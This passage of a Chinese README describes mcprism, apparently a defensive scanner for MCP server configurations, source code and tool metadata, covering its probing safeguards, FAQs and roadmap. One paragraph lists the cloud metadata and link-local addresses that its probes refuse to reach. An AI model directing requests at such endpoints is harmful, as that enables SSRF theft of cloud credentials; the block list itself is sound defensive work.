  A[目标：自动发现 / 文件 / 目录 / URL / 源码树] --> B[分析]
  B --> B1[配置规则<br/>静态 · 能力 · 供应链 · 网络]
  B --> B2[源码 SAST<br/>工具参数到命令 · SSRF · 路径 sink]
  B --> B3[MCP 握手<br/>列出 tools、resources、prompts；投毒检查]
  B1 --> D[策略执行<br/>覆盖 · allow/deny · 网络隔离]
  B2 --> D
  B3 --> D
  D --> E[抑制<br/>接受的风险，带理由和到期时间]
  E --> F[评分 0–100、评级 A–F、合规门]
  F --> G[报告<br/>table · json · sarif · md · html · junit · cyclonedx · csv]
```

静态分析（默认）只读本地配置和源码文件，没有副作用，也不需要联网。动态探测需要显式开启：传入 `--dynamic` 或 `--probe` 时才会启动或连接目标 server。该模式下，被拉起的进程默认只拿到一份受限的环境变量白名单（而不是整个 shell，可用 `--inherit-env` 覆盖），并且出站防护会拒绝重定向、拒绝拨向云元数据和 link-local 地址（169.254.0.0/16、100.100.100.200、fe80::/10）。即便有这些保护，仍应把不可信 server 当作不可信，在沙箱或虚拟机里探测。命令行、URL、证据里出现的密钥在所有报告格式中都会被掩码。自带的演示 server（`examples/testserver`）只模拟风险行为，不会真的执行。代码结构和数据流见 [docs/ARCHITECTURE.md](docs/ARCHITECTURE.md)。

如果设置了 `HTTP_PROXY` 或 `HTTPS_PROXY`，代理可能会自行解析 server 域名；mcprism 无法检查代理侧的 DNS 结果。请同时在代理或网络层配置相同的出站限制。

## 适合什么场景

如果团队希望用一个本地、适合接入 CI 的工具，一起检查 MCP 配置、受支持语言的 server 源码和 server 返回的元数据，mcprism 就适合这个场景：

- macOS、Linux 和 Windows 都可运行单个 Go 二进制，不需要 Python 或 Node 运行时。
- 本地配置和源码检查完全离线；动态探测需显式开启，只枚举能力，不调用工具。
- 可在 CI 中应用策略、基线和严重级门槛，并输出 SARIF、JUnit、CycloneDX
  等机器可读报告。

源码分析使用有范围限制、按语言实现的模式和数据流追踪。如果需要完整程序级数据流、运行时模糊测试或观察工具调用，应搭配专门覆盖这些分析方式的工具。mcprism 报告干净不等于安全认证。

## 常见问题

**mcprism 会调用我的工具或读取我的数据吗？**
它不会调用 `tools/call`。默认动态探测只初始化 server 并枚举能力。显式加上 `--read-content` 后，还会发送 `resources/read` 和 `prompts/get` 请求；server 可能返回文件、MCP App 界面资源以及渲染后的提示词正文。只对可信目标开启。读取内容只在本地扫描，不会保存到报告；规则命中时报告可能包含匹配证据片段。界面 HTML 不会被执行或渲染。

**`inventory save` 和 `inventory verify` 会启动 server 吗？**
会连接远程 server 或启动 stdio 进程来枚举 MCP 能力，但不会调用工具。检查不可信目标时请使用沙箱或不含密钥的专用 runner；锁文件不保存原始描述、schema、元数据或资源 URI。

**它会把数据发到别处吗？**
没有遥测，也不会上传本地配置或报告。`registry search` 和 `registry audit` 会把搜索词发送给官方 MCP Registry，`registry scan` 会发送指定名称以获取公开元数据；其他静态扫描不会联网。动态扫描（`scan --dynamic` / `vet --probe`）会启动或连接你指定的 server，该进程可能执行代码或联网，请在沙箱里运行。探测会拒绝跨 host 重定向、拒绝连接云元数据/link-local 地址，默认也不会把你的 shell 环境传给被拉起的 server。`--read-content` 还会请求 server 读取资源和渲染 prompt，只应在确认这些操作适用时开启。

若使用 HTTP 代理，代理可能自行解析 server 域名，mcprism 无法检查代理侧的 DNS 结果；请在代理或网络层配置出站限制。

**我的 token 会出现在报告里吗？**
不会。URL 里的账号密码、`--api-key`/`--token` 一类参数、`key=value`、`Bearer` 头，以及已知 token 前缀（AWS、GitHub、Slack、GitLab、OpenAI、JWT）会在目标字符串、连接错误和证据里被掩码成 `***`，`inspect` 打印连接错误时也会脱敏。检测仍基于原始值进行，因此脱敏不会造成漏报。

**它和 mcp-scan、mcp-audit 有什么区别？**
目前有多个互不相关的项目使用 “mcp-scan” 和 “mcp-audit” 这类名称，例如
[withaxiom/mcp-scan](https://github.com/withaxiom/mcp-scan)、
[anirudh-mehra/mcp-audit](https://github.com/anirudh-mehra/mcp-audit) 和
[veloxlabsio/mcp-audit](https://github.com/veloxlabsio/mcp-audit)，功能范围也会变化，
因此这里不维护容易过时的竞品功能表。mcprism 专注于离线优先的单个 CLI：结合配置检查、
受支持语言的源码分析、可选的元数据探测，以及 CI 策略和报告。详见
[适合什么场景](#适合什么场景)和[源码分析边界](#源码分析sast)。

**某个发现在我的环境里是误报，怎么办？**
能修就修底层问题；否则可以在抑制清单里带理由和到期时间把它抑制掉。被抑制项仍然可见，到期后自动失效。见 [docs/POLICIES.md](docs/POLICIES.md)。如果规则有误或漏掉了真实风险，可以通过[检测反馈表](https://github.com/HUA503/mcprism/issues/new?template=detection_feedback.yml)提交最小化脱敏示例。

**报告干净就说明 server 安全吗？**
不是。mcprism 报告的是已知、可观测的风险，无法证明某个 server 一定安全，所以只运行你信任的 server。

## 社区与支持

使用问题、工作流分享或功能想法欢迎发到
[GitHub Discussions](https://github.com/HUA503/mcprism/discussions)，可以用中文或英文交流；
新用户可先看[双语入门帖](https://github.com/HUA503/mcprism/discussions/263)。
可复现的缺陷或检测规则误报/漏报请使用[问题表单](https://github.com/HUA503/mcprism/issues/new/choose)。
若发现 mcprism 本身的安全漏洞，请按照 [SECURITY.md](SECURITY.md) 私下报告。
分享示例前请删除凭据、私有 URL 和敏感路径。

## 路线图

以下是当前的工作重点，不代表版本或发布日期承诺；会根据用户反馈和 MCP
生态变化调整优先级。

- **提高检测质量：** 随着 MCP 规范和真实 server 用法演进，增加高信噪比规则并减少误报。
- **深入源码分析：** 扩展有边界的跨文件和数据流追踪，同时准确说明各语言分析器的能力范围，详见 [SAST 分析边界](docs/SAST.md)。
- **让实时检查更安全：** 探索为主动开启的动态探测提供隔离沙箱；静态扫描继续作为安全默认选项。
- **完善客户端覆盖和上手体验：** 跟进客户端与插件配置变化，让扫描发现更容易理解和处理。

欢迎在 [GitHub Discussions](https://github.com/HUA503/mcprism/discussions)
分享脱敏后的配置样例或参与优先级讨论。可复现的漏报、误报和缺陷请使用
[问题表单](https://github.com/HUA503/mcprism/issues/new/choose)。

## 贡献

欢迎提 issue 和 PR。配置、能力及工具/提示元数据规则位于 `internal/rules`，源码数据流检查位于 `internal/sast`；贡献规则时请同时考虑正例和安全的反例，并映射到 OWASP MCP 风险。详见[贡献指南](CONTRIBUTING.zh-CN.md)和[代码结构说明](docs/ARCHITECTURE.md)。提 PR 前请跑 `go vet ./... && go test ./...`。

## 许可证

[MIT](LICENSE) © mcprism contributors。

mcprism 是防御工具。它报告风险，但不能证明某个 server 一定安全；报告干净也不代表可以信任一个你并不了解的 server。
